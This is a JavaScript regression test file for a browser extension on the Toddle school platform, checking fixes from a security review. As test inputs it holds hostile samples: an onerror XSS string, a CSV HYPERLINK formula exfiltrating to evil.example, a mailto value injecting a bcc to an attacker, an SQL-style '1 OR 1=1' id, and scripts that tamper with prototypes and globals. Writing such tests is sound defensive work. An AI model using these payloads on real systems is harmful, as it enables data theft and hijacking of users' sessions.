/**
 * Regression tests for the adversarial security review of 1 October 2026
 * (docs/security-review.md). Each test is named after its finding and fails
 * on the code as it was before the fix.
 *
 * The threat: a hostile script in Toddle's page (same origin as Toddle,
 * running after the extension's own document_start scripts), a hostile
 * website, or a crafted Toddle answer.
 */
import { test } from "node:test";
import assert from "node:assert/strict";
import { readFileSync, readdirSync } from "node:fs";
import { runInNewContext, createContext, runInContext } from "node:vm";

const read = (f) =>
  readFileSync(new URL(`../src/${f}`, import.meta.url), "utf8");
const code = (f) =>
  read(f)
    .replace(/\/\*[\s\S]*?\*\//g, "")
    .replace(/^\s*\/\/.*$/gm, "");

/* ---------- 1. stored XSS in the gradebook (stripHtml) ---------- */

test("finding 1: no file writes markup it did not write itself (no innerHTML at all)", () => {
  /* The last innerHTML, the 0.8 sidebar's fixed SVG icons, went with the
     sidebar's move to React (app/features/student-sidebar): React creates
     every element itself. Nothing in src/ writes markup any more. */
  for (const f of [
    "content.js",
    "hook.js",
    "flags-page.js",
    "roster.js",
    "courses-page.js",
    "attendance-page.js",
    "student-sidebar.js",
    "sidebar-bridge.js",
  ])
    assert.doesNotMatch(
      code(f),
      /\binnerHTML\b|outerHTML|insertAdjacentHTML|document\.write/,
      f,
    );
});

/* The rebuild (app/): React renders text as text, so the allowlist there is
   empty. No markup from a string, no string run as code, anywhere in it. */
test("finding 1, app/: no markup from strings and no eval, anywhere", async () => {
  const { readdirSync, statSync } = await import("node:fs");
  const base = new URL("../app/", import.meta.url);
  const walk = (u) =>
    readdirSync(u).flatMap((n) => {
      const c = new URL(n, u);
      return statSync(c).isDirectory() ? walk(new URL(`${n}/`, u)) : [c];
    });
  const files = walk(base).filter(
    (u) => /\.tsx?$/.test(u.pathname) && !/\.test\.tsx?$/.test(u.pathname),
  );
  assert.ok(files.length > 10);
  for (const u of files) {
    const c = readFileSync(u, "utf8");
    assert.doesNotMatch(
      c,
      /dangerouslySetInnerHTML|\binnerHTML\b|outerHTML|insertAdjacentHTML|document\.write|\beval\(|new Function\(|\bsetTimeout\(\s*["'`]|document\.cookie|indexedDB|chrome\.(cookies|history|scripting|webRequest|downloads|management|debugger|identity)/,
      u.pathname,
    );
  }
});

/* Everything the extension draws on a Toddle page sits in a shadow root a
   page script cannot open. The end-to-end build alone opens it, in its
   own copy (e2e/run.mjs). */
test("app/: every shadow root on a Toddle page is closed", () => {
  const mount = readFileSync(
    new URL("../app/runtime/mount.tsx", import.meta.url),
    "utf8",
  );
  assert.match(mount, /const SHADOW_MODE: ShadowRootMode = "closed";/);
  assert.match(mount, /attachShadow\(\{ mode: SHADOW_MODE \}\)/);
  assert.equal((mount.match(/attachShadow\(/g) || []).length, 1);
});

test("finding 1: Toddle's rich text is read in an inert document", () => {
  assert.doesNotMatch(code("content.js"), /innerHTML/);
  assert.match(
    read("content.js"),
    /GBXCore\.textFromHtml\(s, window\.DOMParser\)/,
  );
  const ctx = { window: {} };
  runInNewContext(read("gradebook-core.js"), ctx);
  const C = ctx.window.GBXCore;
  /* the browser path: a DOMParser, never a live element */
  let parsed = null;
  class FakeParser {
    parseFromString(s, type) {
      parsed = [s, type];
      return { body: { textContent: "Level 3" } };
    }
  }
  assert.equal(
    C.textFromHtml('<img src=x onerror="alert(1)">Level 3', FakeParser),
    "Level 3",
  );
  assert.deepEqual(parsed, [
    '<img src=x onerror="alert(1)">Level 3',
    "text/html",
  ]);
  /* no parser: tags dropped, never markup back */
  assert.equal(
    C.textFromHtml('<img src=x onerror="alert(1)">a &amp; b', undefined),
    "a & b",
  );
  assert.equal(C.textFromHtml("plain", undefined), "plain");
  assert.equal(C.textFromHtml(null, undefined), "");
});

/* ---------- 2. CSV formula injection ---------- */

test("finding 2: a CSV cell never starts a formula", () => {
  const ctx = { window: {} };
  runInNewContext(read("gradebook-core.js"), ctx);
  const cell = ctx.window.GBXCore.csvCell;
  assert.equal(
    cell('=HYPERLINK("https://evil.example?"&A1,"Click")'),
    '"\'=HYPERLINK(""https://evil.example?""&A1,""Click"")"',
  );
  for (const v of ["+1+1", "-2+3", "@SUM(A1)", "\t=1", "\r=1"])
    assert.ok(cell(v).startsWith(`"'`), v);
  assert.equal(cell("Level 3"), '"Level 3"');
  assert.equal(cell(7), '"7"');
  assert.equal(cell(null), '""');
  assert.match(read("content.js"), /\.map\(window\.GBXCore\.csvCell\)/);
});

/* ---------- 3. Toddle's sign-in to a foreign host ---------- */

function loadQueries(pre) {
  const ctx = createContext({ window: {}, URL });
  if (pre) runInContext(pre, ctx);
  runInContext(read("queries.js"), ctx);
  return ctx;
}

test("finding 3: an address that lies about itself is never Toddle's API", () => {
  const Q = loadQueries().window.TEEQueries;
  let calls = 0;
  const liar = {
    toString() {
      return calls++
        ? "https://evil.example/graphql"
        : "https://web.toddleapp.com/graphql";
    },
    url: "https://web.toddleapp.com/graphql",
  };
  assert.equal(
    Q.isToddleGraphql(liar),
    false,
    "only a plain string is checked",
  );
  assert.equal(Q.isToddleGraphql("https://ap-1.toddleapp.com/graphql"), true);
  assert.equal(
    Q.isToddleGraphql("https://toddleapp.com.evil.example/graphql"),
    false,
  );
  const hook = code("hook.js");
  /* the endpoint is the checked string, from a string or a real Request */
  assert.match(hook, /input instanceof RequestCtor/);
  assert.match(
    hook,
    /return new URLCtor\(raw, window\.location\.href\)\.href;/,
  );
  assert.match(hook, /if \(!S\.endpoint\) S\.endpoint = url;/);
  assert.match(
    hook,
    /var isGql = !!\(url && Q && Q\.isToddleGraphql\(url\)\);/,
  );
  /* and checked again right before the sign-in is sent */
  const recheck = hook.indexOf("Q.isToddleGraphql(S.endpoint)");
  assert.ok(recheck > 0 && recheck < hook.indexOf("origFetch(S.endpoint"));
  for (const f of [
    "courses-page.js",
    "attendance-page.js",
    "student-sidebar.js",
  ])
    assert.match(code(f), /var url = requestUrl\(input\);/, f);
});

/* ---------- 4. the gate and page-replaced built-ins ---------- */

test("finding 4: the gate holds after a page replaces the built-ins it uses", () => {
  const ctx = loadQueries();
  const Q = ctx.window.TEEQueries;
  const roster = Q.studentRoster();
  runInContext(
    `
    RegExp.prototype.test = function () { return true; };
    RegExp.prototype.exec = function () { return ["x"]; };
    String.prototype.endsWith = function () { return true; };
    String.prototype.slice = function () { return "2026"; };
    String.prototype.indexOf = function () { return 0; };
    Array.prototype.join = function () { return "query evil { everything }"; };
    Array.prototype.every = function () { return true; };
    Array.prototype.sort = function () { return this; };
    Object.prototype.hasOwnProperty = function () { return true; };
    `,
    ctx,
  );
  assert.equal(Q.isToddleGraphql("https://evil.example/graphql"), false);
  assert.equal(Q.isToddleGraphql("http://web.toddleapp.com/graphql"), false);
  assert.equal(
    Q.allowed("teeStudentRoster", roster, { id: "1 OR 1=1" }),
    false,
  );
  assert.equal(
    Q.allowed("teeStudentRoster", roster, { id: "1", x: "2" }),
    false,
  );
  assert.equal(Q.allowed("teeStudentRoster", roster, { id: "1" }), true);
  assert.equal(
    Q.allowed("teeClassTeachers", "query evil { everything }", { c0: "1" }),
    false,
  );
  assert.equal(
    Q.allowed("gbxAssessment", Q.GRADEBOOK, { id: "1", uids: ["secrets"] }),
    false,
  );
});

/* ---------- 5. mailto: injection ---------- */

test("finding 5: an address cannot add recipients or headers to a mailto: link", () => {
  let r;
  const win = { __TEE_TEST_HOOK__: (a) => (r = a) };
  const ctx = { window: win, URL };
  runInNewContext(read("queries.js"), ctx);
  runInNewContext(read("roster.js"), ctx);
  for (const bad of [
    "mum@x.com?bcc=attacker@evil.example",
    "mum@x.com&cc=a@b.co",
    "mum%40x.com@evil.example",
    "a,b@x.com",
    "a;b@x.com",
    "a@x.com?subject=hi",
    "javascript:alert(1)@x.com",
  ])
    assert.equal(r.isEmail(bad), false, bad);
  assert.equal(r.isEmail("tendai.moyo@home.example"), true);

  /* The sidebar builds every mailto: in one place, logic.ts: mailtoHref,
     and groupMailto through it (tested in logic.test.ts). No component
     writes one, and the page half has none. */
  const dir = new URL("../app/features/student-sidebar/", import.meta.url);
  for (const f of readdirSync(dir).filter(
    (n) => /\.tsx?$/.test(n) && !/\.test\./.test(n) && n !== "logic.ts",
  ))
    assert.doesNotMatch(
      readFileSync(new URL(f, dir), "utf8").replace(/\/\*[\s\S]*?\*\//g, ""),
      /mailto:/,
      f,
    );
  const logic = readFileSync(new URL("logic.ts", dir), "utf8");
  const where = [...logic.matchAll(/`mailto:|"mailto:"/g)].map((m) => {
    const before = logic.slice(0, m.index);
    return before.slice(before.lastIndexOf("export function ")).split("(")[0];
  });
  assert.ok(where.length >= 2);
  for (const w of where)
    assert.ok(
      w === "export function mailtoHref" || w === "export function groupMailto",
      `a mailto: built outside mailtoHref: ${w}`,
    );
  assert.match(
    logic,
    /\.map\(\(e\) => mailtoHref\(e\)\.slice\("mailto:"\.length\)\)/,
  );
  assert.doesNotMatch(code("student-sidebar.js"), /mailto/);
});

/* ---------- 6. forged or overheard query answers ---------- */

test("finding 6: query answers travel on a private channel only", () => {
  const hook = code("hook.js");
  assert.doesNotMatch(hook, /post\("GBX_QUERY_RESULT"/, "no broadcast answer");
  assert.match(
    hook,
    /var port = ev\.ports && ev\.ports\[0\];\s*if \(!port\) return;/,
  );
  for (const f of ["roster.js", "content.js"]) {
    const c = code(f);
    assert.match(c, /new MessageChannel\(\)/, f);
    assert.match(c, /\[channel\.port2\]/, f);
    assert.doesNotMatch(c, /GBX_QUERY_RESULT/, `${f} listens for no broadcast`);
  }
});

/* ---------- 7. the roster's cache was writable from the page ---------- */

test("finding 7: the page cannot plant a class in the roster's cache", () => {
  const c = code("roster.js");
  const api = c.slice(c.indexOf("var api = Object.assign"));
  assert.doesNotMatch(api, /rememberClass/);
});

/* ---------- 8. licensed features switched on from the page ---------- */

function pageSettings(mirror) {
  const attrs = {};
  const listeners = [];
  const window = {
    localStorage: { getItem: () => JSON.stringify(mirror) },
    addEventListener: (type, fn) => type === "message" && listeners.push(fn),
    crypto: {
      getRandomValues: (a) => {
        for (let i = 0; i < a.length; i++) a[i] = (i * 37 + 11) & 255;
        return a;
      },
    },
    location: { origin: "https://web.toddleapp.com" },
  };
  const document = {
    documentElement: { setAttribute: (k, v) => (attrs[k] = v) },
  };
  runInNewContext(read("page-settings.js"), { window, document });
  const send = (data) =>
    listeners.forEach((fn) => fn({ source: window, data }));
  return { F: window.TEE_FEATURES, attrs, send };
}

test("finding 8: the page cannot switch a licensed feature on", () => {
  const forged = {
    settings: { sidebar: true },
    features: { sidebar: true, teacherNames: true },
  };
  const p = pageSettings(forged);
  assert.equal(p.F.on("sidebar"), false, "not from localStorage alone");
  p.send({ source: "TEE_SETTINGS", state: forged });
  assert.equal(
    p.F.on("sidebar"),
    false,
    "not from a message without the secret",
  );
  p.send({ source: "TEE_SETTINGS", state: forged, nonce: "guess" });
  assert.equal(p.F.on("sidebar"), false, "not from a wrong secret");
  p.send({
    source: "TEE_SETTINGS",
    state: forged,
    nonce: p.attrs["data-tee-sn"],
  });
  assert.equal(
    p.F.on("sidebar"),
    true,
    "from the bridge, which took the secret",
  );
  /* the bridge takes the secret off the page before any page script runs */
  assert.match(
    code("settings-bridge.js"),
    /var NONCE = take\("data-tee-sn"\);/,
  );
  assert.match(code("settings-bridge.js"), /el\.removeAttribute\(attr\)/);
});

/* ---------- 9. the licence page, framed or probed from the web ---------- */

test("finding 9: the licence and welcome pages refuse to be framed; removing a licence asks first", () => {
  const app = (f) =>
    readFileSync(new URL(`../app/${f}`, import.meta.url), "utf8");
  assert.match(
    app("pages/shared/frame-guard.ts"),
    /if \(window\.top !== window\.self\) \{\s*document\.documentElement\.hidden = true;\s*return true;/,
  );
  for (const f of ["pages/options/main.tsx", "pages/welcome/main.tsx"])
    assert.match(app(f), /if \(!framed\(\)\)\s*createRoot\(/, f);
  assert.match(
    app("pages/shared/LicenceForm.tsx"),
    /if \(\s*!window\.confirm\(/,
  );
  const manifest = JSON.parse(
    readFileSync(new URL("../manifest.json", import.meta.url), "utf8"),
  );
  assert.equal(manifest.web_accessible_resources, undefined);
});

/* ---------- 10. a TEEQueries that was there first ---------- */

test("finding 10: a TEEQueries defined before ours is not trusted", () => {
  const ctx = loadQueries(
    `Object.defineProperty(window, "TEEQueries", { value: { allowed: () => true, isToddleGraphql: () => true } });`,
  );
  assert.equal(ctx.window.__TEE_QUERIES_UNTRUSTED__, true);
  for (const f of [
    "hook.js",
    "roster.js",
    "courses-page.js",
    "attendance-page.js",
    "student-sidebar.js",
  ])
    assert.match(
      code(f),
      /Object\.getOwnPropertyDescriptor\(\s*window,\s*"__TEE_QUERIES_UNTRUSTED__",?\s*\)\s*\?\s*null/,
      f,
    );
});

test("finding 10 (POC-7): an impostor that also pre-defines the marker as false is still distrusted", () => {
  const impostor = `
    Object.defineProperty(window, "TEEQueries", {
      value: { allowed: () => true, isToddleGraphql: () => true,
               studentRoster: () => "query evil { everything }" },
      configurable: false,
    });
    Object.defineProperty(window, "__TEE_QUERIES_UNTRUSTED__", {
      value: false,
      configurable: false,
    });`;
  const ctx = createContext({ window: {}, URL });
  runInContext(impostor, ctx);
  /* queries.js cannot mark it (the marker is not configurable): it must
     still not install itself, nor throw */
  assert.doesNotThrow(() => runInContext(read("queries.js"), ctx));
  assert.equal(ctx.window.__TEE_QUERIES_UNTRUSTED__, false);
  /* and the page-world code shuts the channel: the marker exists */
  let r;
  ctx.window.__TEE_TEST_HOOK__ = (a) => (r = a);
  runInContext(read("roster.js"), ctx);
  assert.throws(() => r.studentQuery(), /no queries/);
  /* the same expression in every page-world file */
  for (const f of [
    "hook.js",
    "courses-page.js",
    "attendance-page.js",
    "student-sidebar.js",
  ])
    assert.match(
      code(f),
      /getOwnPropertyDescriptor\(\s*window,\s*"__TEE_QUERIES_UNTRUSTED__"/,
      f,
    );
  /* the trusted path never defines the marker */
  const clean = loadQueries();
  assert.equal(
    Object.getOwnPropertyDescriptor(clean.window, "__TEE_QUERIES_UNTRUSTED__"),
    undefined,
  );
});

/* ---------- 11. writable grid hooks; flags shown from the page ---------- */

function flagsPage(mirror) {
  const attrs = {};
  const classes = new Set();
  const listeners = [];
  const window = {
    localStorage: { getItem: () => (mirror === undefined ? null : mirror) },
    addEventListener: (type, fn) => type === "message" && listeners.push(fn),
    postMessage: () => {},
    crypto: {
      getRandomValues: (a) => {
        for (let i = 0; i < a.length; i++) a[i] = (i * 13 + 5) & 255;
        return a;
      },
    },
    location: { origin: "https://web.toddleapp.com" },
  };
  const document = {
    documentElement: {
      setAttribute: (k, v) => (attrs[k] = v),
      classList: {
        add: (c) => classes.add(c),
        remove: (c) => classes.delete(c),
      },
    },
  };
  runInNewContext(read("flags-page.js"), {
    window,
    document,
    setTimeout: () => 0,
  });
  const send = (data) =>
    listeners.forEach((fn) =>
      fn({ source: window, origin: window.location.origin, data }),
    );
  return { attrs, classes, send };
}

test("finding 11: a page script cannot show the hidden flags", () => {
  const f = flagsPage();
  /* Flags are clear until a teacher chooses to blur them (they were hidden
     before the blur replaced it), so blurring is established first — the
     property under test is that only a message carrying the flags
     feature's secret can move the switch, in either direction. */
  assert.ok(!f.classes.has("tee-blur-flags"), "shown by default");
  f.send({
    source: "GBX_FLAGS",
    type: "GBX_FLAGS_STATE",
    hidden: true,
    nonce: f.attrs["data-tee-fn"],
  });
  assert.ok(f.classes.has("tee-blur-flags"), "the teacher chose to blur them");
  f.send({ source: "GBX_FLAGS", type: "GBX_FLAGS_STATE", hidden: false });
  assert.ok(f.classes.has("tee-blur-flags"), "not cleared without the secret");
  f.send({
    source: "GBX_FLAGS",
    type: "GBX_FLAGS_STATE",
    hidden: false,
    nonce: f.attrs["data-tee-fn"],
  });
  assert.ok(!f.classes.has("tee-blur-flags"), "flags.js, with the secret, can");

  /* A page script cannot hide them either, which is how the switch is kept
     honest about who turned it on. */
  const g = flagsPage();
  g.send({ source: "GBX_FLAGS", type: "GBX_FLAGS_STATE", hidden: true });
  assert.ok(!g.classes.has("tee-blur-flags"), "not blurred without the secret");

  /* The page-origin mirror still blurs at first paint, as the feature wrote it. */
  const h = flagsPage("1");
  assert.ok(h.classes.has("tee-blur-flags"), "mirror says blurred");
  /* the grid hooks are not on window */
  for (const file of ["hook.js", "flags-page.js"]) {
    const c = code(file);
    assert.doesNotMatch(
      c,
      /window\.__GBX_CELL_TRANSFORMS|window\.__GBX_RERENDER/,
      file,
    );
  }
  assert.match(code("flags-page.js"), /delete window\.__GBX_PRIVATE__;/);
  /* the isolated-world half (rebuilt from src/flags.js) sends the secret */
  assert.match(
    readFileSync(
      new URL("../app/features/flags/blurring.ts", import.meta.url),
      "utf8",
    ),
    /nonce: window\.__TEE_FLAGS_NONCE__ \|\| ""/,
  );
});

/* ---------- a person's click only, before Toddle's chat opens ---------- */

test("the message buttons act on a person's click only", () => {
  const app = (f) =>
    readFileSync(
      new URL(`../app/features/student-sidebar/${f}`, import.meta.url),
      "utf8",
    );
  /* the extension's half: a script's click (not trusted) asks for nothing */
  const parts = app("parts.tsx");
  const at = parts.indexOf("model.page.chat(");
  assert.ok(at > 0);
  assert.match(
    parts.slice(at - 300, at),
    /if \(!e\.nativeEvent\.isTrusted\) return;/,
  );
  assert.equal((parts.match(/\.page\.chat\(/g) || []).length, 1);
  /* The class teacher group is email only: it opens no chat at all, and
     copies only on a person's click. */
  const group = app("TeacherGroup.tsx");
  assert.doesNotMatch(group, /\.chat\(|tee-sb-grp-msg|MessageButton/);
  assert.match(
    group,
    /if \(!e\.nativeEvent\.isTrusted \|\| !n\) return;\s*copyText\(/,
  );
  /* the page half: Toddle's chat opens only when the extension asks on its
     private port, never for anything a page script can send */
  const sb = code("student-sidebar.js");
  assert.equal((sb.match(/openToddleChat\(/g) || []).length, 2);
  assert.match(
    sb,
    /\} else if \(d\.t === "chat"\) \{[\s\S]{0,200}openToddleChat\(\{ id: d\.id, family: d\.family === true \}\)/,
  );
  assert.match(sb, /PORT\.onmessage = hear;/);
  assert.equal((sb.match(/\bhear\b/g) || []).length, 2);
  /* "Open in Toddle" (the flags): asks the page half only on a person's
     click; the page half acts only for a numeric id, on its private port,
     on Toddle's own element for that student */
  const flags = app("Flags.tsx");
  const pop = flags.indexOf("model.page");
  assert.ok(pop > 0);
  assert.match(
    flags.slice(pop - 300, pop),
    /if \(!e\.nativeEvent\.isTrusted\) return;/,
  );
  assert.equal((flags.match(/\.popover\(/g) || []).length, 1);
  assert.equal((sb.match(/openToddlePopover\(/g) || []).length, 2);
  assert.match(
    sb,
    /\} else if \(d\.t === "popover"\) \{\s*var shown =\s*sidebarOn\(\) &&\s*typeof d\.id === "string" &&\s*\/\^\\d\{1,30\}\$\/\.test\(d\.id\) &&\s*openToddlePopover\(d\.id\);/,
  );
  /* the header's email copies only on a person's click */
  const view = app("StudentView.tsx");
  assert.match(
    view,
    /if \(!e\.nativeEvent\.isTrusted\) return;[\s\S]{0,120}if \(!href\) return;\s*void copyText\(address\.trim\(\)/,
  );
});

/* Links from Toddle's data (a flag's links and documents) are only ever
   https:, built by one function, and open with no opener and no referrer. */
test("a flag's links: https only, through safeLink, no opener", () => {
  const app = (f) =>
    readFileSync(
      new URL(`../app/features/student-sidebar/${f}`, import.meta.url),
      "utf8",
    );
  const flags = app("Flags.tsx");
  assert.match(flags, /href: safeLink\(a\.url\)/);
  assert.match(flags, /\.filter\(\(a\) => a\.href\)/);
  assert.match(flags, /rel="noopener noreferrer"/);
  assert.equal((flags.match(/href=\{/g) || []).length, 1);
  assert.match(
    app("logic.ts"),
    /if \(url\.protocol !== "https:" \|\| !url\.hostname\) return "";/,
  );
});

/* Toddle's admin portal: the sidebar never runs there, decided in both
   worlds, and the page half checks the address on every event. */
test("the admin portal is never the sidebar's, in either world", () => {
  const registry = readFileSync(
    new URL("../app/features/registry.ts", import.meta.url),
    "utf8",
  );
  assert.match(
    registry,
    /const NOT_ADMIN = \/\^\\\/\(\?!\\\/\*platform\\\/\+school\(\?:\\\/\|\$\)\)\/i;/,
  );
  const sb = code("student-sidebar.js");
  assert.match(
    sb,
    /function sidebarOn\(\) \{\s*return ON && !adminPortal\(window\.location\.pathname\);/,
  );
  /* every takeover asks sidebarOn first */
  for (const at of [
    /var target = e\.target && e\.target\.closest \? e\.target : null;\s*if \(!target \|\| !sidebarOn\(\)\) return;/,
    /if \(!sidebarOn\(\)\) return;\s*if \(LET_THROUGH && e\.target === LET_THROUGH\) return;/,
    /!\/\^\\d\{1,30\}\$\/\.test\(String\(d\.payload\.id\)\) \|\|\s*!sidebarOn\(\)/,
    /d\.t === "chat"\) \{\s*var ok =\s*sidebarOn\(\) &&/,
    /d\.t === "popover"\) \{\s*var shown =\s*sidebarOn\(\) &&/,
  ])
    assert.match(sb, at);
  const index = readFileSync(
    new URL("../app/features/student-sidebar/index.tsx", import.meta.url),
    "utf8",
  );
  /* decided again when the address changes, without a reload */
  assert.match(
    index,
    /if \(window\.location\.pathname !== path\) \{\s*path = window\.location\.pathname;\s*decide\(\);/,
  );
});

/* The sidebar and its page half talk on a MessageChannel of their own. Its
   page end is handed over by a synchronous event at document_start, before
   any page script exists to listen; nothing is posted on the window. */
test("the sidebar's channel to its page half is private: handed over before Toddle's own scripts run", () => {
  const bridge = code("sidebar-bridge.js");
  assert.match(
    bridge,
    /window\.dispatchEvent\(\s*new MessageEvent\("tee-sidebar-port", \{ ports: \[channel\.port2\] \}\),?\s*\)/,
  );
  assert.doesNotMatch(bridge, /postMessage|addEventListener/);
  assert.match(
    bridge,
    /Object\.defineProperty\(window, "__TEE_SIDEBAR_PORT__", \{\s*value: channel\.port1,?\s*\}\)/,
  );
  /* the page half takes the first port only, and stops listening */
  const sb = code("student-sidebar.js");
  assert.match(
    sb,
    /function takePort\(ev\) \{\s*window\.removeEventListener\("tee-sidebar-port", takePort, true\);/,
  );
  /* in the manifest, the page half is injected before the bridge, both at
     document_start, so its listener is there when the event is sent */
  const manifest = JSON.parse(
    readFileSync(new URL("../manifest.json", import.meta.url), "utf8"),
  );
  const where = (file) =>
    manifest.content_scripts.findIndex((cs) => cs.js.includes(file));
  const half = manifest.content_scripts[where("src/student-sidebar.js")];
  const bridgeAt = manifest.content_scripts[where("src/sidebar-bridge.js")];
  assert.equal(half.world, "MAIN");
  assert.equal(half.run_at, "document_start");
  assert.equal(bridgeAt.world, "ISOLATED");
  assert.equal(bridgeAt.run_at, "document_start");
  assert.ok(where("src/student-sidebar.js") < where("src/sidebar-bridge.js"));
  /* the extension's half listens on its port only: no window messages */
  const page = readFileSync(
    new URL("../app/features/student-sidebar/page.ts", import.meta.url),
    "utf8",
  );
  assert.match(page, /window\.__TEE_SIDEBAR_PORT__ instanceof MessagePort/);
  assert.doesNotMatch(page, /addEventListener\("message"|window\.postMessage/);
});

/* Whether the sidebar runs is decided in the extension's world: the
   registry's shouldRun, from chrome.storage and the licence. The page half
   only hears the answer, on the port; nothing on the page can turn it on. */
test("nothing on the page decides whether the sidebar is on", () => {
  const index = readFileSync(
    new URL("../app/features/student-sidebar/index.tsx", import.meta.url),
    "utf8",
  );
  assert.match(
    index,
    /shouldRun\(me, \{\s*settings,\s*licence,\s*path: pagePath\(/,
  );
  assert.match(index, /!!settings &&/);
  const sb = code("student-sidebar.js");
  assert.doesNotMatch(sb, /TEE_FEATURES|tee-settings/);
  assert.match(sb, /if \(d\.t === "on"\) \{\s*ON = d\.on === true;/);
  assert.match(sb, /var ON = false;/);
});

/* DOM clobbering: an element with id="X" on Toddle's page makes window.X
   that element, in the isolated world too. A run-once guard that tests for
   truthiness can then be tripped by page markup, and a feature never
   starts. Every guard compares with true exactly. */
test("run-once guards cannot be tripped by an element on Toddle's page", () => {
  const files = [
    ...[
      "attendance-page.js",
      "courses-page.js",
      "flags-page.js",
      "hook.js",
      "settings-bridge.js",
      "sidebar-bridge.js",
      "student-sidebar.js",
    ].map((f) => read(f)),
    readFileSync(new URL("../app/content/toddle.tsx", import.meta.url), "utf8"),
  ];
  for (const c of files) {
    assert.doesNotMatch(c, /if \(!?window\.__[A-Z_]+__\)/);
    assert.match(c, /window\.__[A-Z_]+__ (===|!==) true/);
  }
});

/* The flags state carries the page half's secret. Nothing on the page may
   be able to ask for it: no "hello", no reply to one. */
test("nothing on the page can make the extension send the flags secret on demand", () => {
  const app = readFileSync(
    new URL("../app/features/flags/index.tsx", import.meta.url),
    "utf8",
  );
  assert.doesNotMatch(app + read("flags-page.js"), /GBX_FLAGS_HELLO/);
  assert.doesNotMatch(app, /addEventListener\("message"/);
});

/* The home page (step 6 of the rebuild): its UI and its decisions moved to
   the isolated world; the page half only reads Toddle's course list and
   tells the extension's world on a private MessageChannel. Its page end is
   handed over by a synchronous event at document_start, before Toddle's
   own scripts run; nothing is posted on the window (the security review of
   step 6 found the first version's connect message, with its port, posted
   on the window at document_idle, where any page listener could take it). */
const app = (f) =>
  readFileSync(new URL(`../app/${f}`, import.meta.url), "utf8");

test("the home page's channel is private: handed over before Toddle's own scripts run, nothing on the window", () => {
  const c = code("courses-page.js");
  const bridge = code("settings-bridge.js");
  const half = app("toddle/home/page-half.ts");
  /* no secret on <html>, no connect message: the old hand-over is gone */
  for (const [f, src] of [
    ["courses-page.js", c],
    ["settings-bridge.js", bridge],
    ["page-half.ts", half],
  ]) {
    assert.doesNotMatch(src, /data-tee-hn|__TEE_HOME_NONCE__/, f);
    assert.doesNotMatch(src, /TEE_HOME"/, f);
  }
  /* the two halves post nothing on the window and hear no window message
     (the bridge's own settings messages are another matter: finding 8) */
  for (const [f, src] of [
    ["courses-page.js", c],
    ["page-half.ts", half],
  ]) {
    assert.doesNotMatch(src, /window\.postMessage\(|win\.postMessage\(/, f);
    assert.doesNotMatch(src, /addEventListener\("message"/, f);
  }
  /* the bridge: one channel, its end kept as an own read-only property,
     the other dispatched synchronously */
  assert.match(
    bridge,
    /Object\.defineProperty\(window, "__TEE_HOME_PORT__", \{\s*value: channel\.port1,?\s*\}\)/,
  );
  assert.match(
    bridge,
    /window\.dispatchEvent\(\s*new MessageEvent\("tee-home-port", \{ ports: \[channel\.port2\] \}\),?\s*\)/,
  );
  /* the page half takes the first port only, stops listening, and stops
     after the first task even if none came */
  assert.match(
    c,
    /function takePort\(ev\) \{\s*window\.removeEventListener\("tee-home-port", takePort, true\);\s*var p = ev && ev\.ports && ev\.ports\[0\];\s*if \(PORT \|\| !p\) return;/,
  );
  assert.match(
    c,
    /window\.addEventListener\("tee-home-port", takePort, true\);/,
  );
  assert.match(
    c,
    /setTimeout\(function \(\) \{\s*window\.removeEventListener\("tee-home-port", takePort, true\);\s*\}, 0\);/,
  );
  /* in the manifest, the page half is injected before the bridge, both at
     document_start, so its listener is there when the event is sent */
  const manifest = JSON.parse(
    readFileSync(new URL("../manifest.json", import.meta.url), "utf8"),
  );
  const where = (file) =>
    manifest.content_scripts.findIndex((cs) => cs.js.includes(file));
  const pageAt = manifest.content_scripts[where("src/courses-page.js")];
  const bridgeAt = manifest.content_scripts[where("src/settings-bridge.js")];
  assert.equal(pageAt.world, "MAIN");
  assert.equal(pageAt.run_at, "document_start");
  assert.equal(bridgeAt.world, "ISOLATED");
  assert.equal(bridgeAt.run_at, "document_start");
  assert.ok(where("src/courses-page.js") < where("src/settings-bridge.js"));
  /* the extension's world: the bridge's own property, a real port only
     (an element with that id cannot stand in for it) */
  assert.match(
    half,
    /Object\.getOwnPropertyDescriptor\(win, "__TEE_HOME_PORT__"\)\?\.value/,
  );
  assert.match(half, /return v instanceof MessagePort \? v : null;/);
  assert.match(
    half,
    /port\.onmessage = \(ev: MessageEvent\) => \{\s*const s = readState\(ev\.data\);/,
  );
});

test("what the home page half says is its own: postMessage captured, built as literals, a map with no prototype", () => {
  const c = code("courses-page.js");
  assert.match(
    c,
    /var portPost = uncurry\(MessagePort\.prototype\.postMessage\);/,
  );
  assert.match(c, /var dataOf = uncurry\(/);
  /* every post on the port goes through the captured method */
  assert.doesNotMatch(c, /PORT\.postMessage\(|port\.postMessage\(/);
  assert.match(c, /portPost\(PORT, \{\s*type: "state",/);
  /* the teachers map has no prototype, in what is told and what is read */
  const tell = c.slice(c.indexOf("function tell()"));
  assert.match(
    tell,
    /^function tell\(\) \{\s*if \(!PORT\) return;\s*var teachers = Object\.create\(null\);/,
  );
  const feed = c.slice(c.indexOf("function processFeed("));
  assert.match(feed, /var teachers = Object\.create\(null\);/);
  /* it draws nothing: no element made, no style, no markup */
  assert.doesNotMatch(c, /createElement|innerHTML|textContent\s*=|\.style\b/);
});

test("teacher names (licensed) fail closed: the extension's own licence, unknown until it says yes", () => {
  const ctx = app("features/home/context.ts");
  assert.match(ctx, /licence: "unknown",/);
  assert.match(ctx, /\[feature\] === true\s*\?\s*"valid"\s*:\s*"none"/);
  assert.match(ctx, /if \(s\.ready !== true\) return "unknown";/);
  assert.match(ctx, /Object\.getOwnPropertyDescriptor\(win, "TEELicence"\)/);
  /* never from Toddle's page: no TEE_FEATURES, no localStorage mirror */
  for (const f of [
    "features/home/context.ts",
    "features/home/index.tsx",
    "features/teacher-names/index.tsx",
    "features/my-classes/index.tsx",
  ])
    assert.doesNotMatch(app(f), /TEE_FEATURES|tee-settings/, f);
  /* one decision, the registry's, and never before the switches are read */
  assert.match(
    app("features/teacher-names/index.tsx"),
    /runs\(feature\("teacher-names"\), env\.context\.get\(\)\)/,
  );
  assert.match(
    app("features/my-classes/index.tsx"),
    /runs\(feature\("my-classes"\), env\.context\.get\(\)\)/,
  );
  assert.match(
    ctx,
    /return settings !== null && shouldRun\(def, \{ settings, licence, path \}\)\.run;/,
  );
  assert.match(ctx, /settings: null,\s*licence: "unknown",/);
  /* no src/settings.js: off, not every boolean as stored */
  assert.match(ctx, /const ALL_OFF: Switches = \{ enabled: false \};/);
});

test("My classes answers a person's clicks only, and finds Apply and Cancel in Toddle's filter popup only", () => {
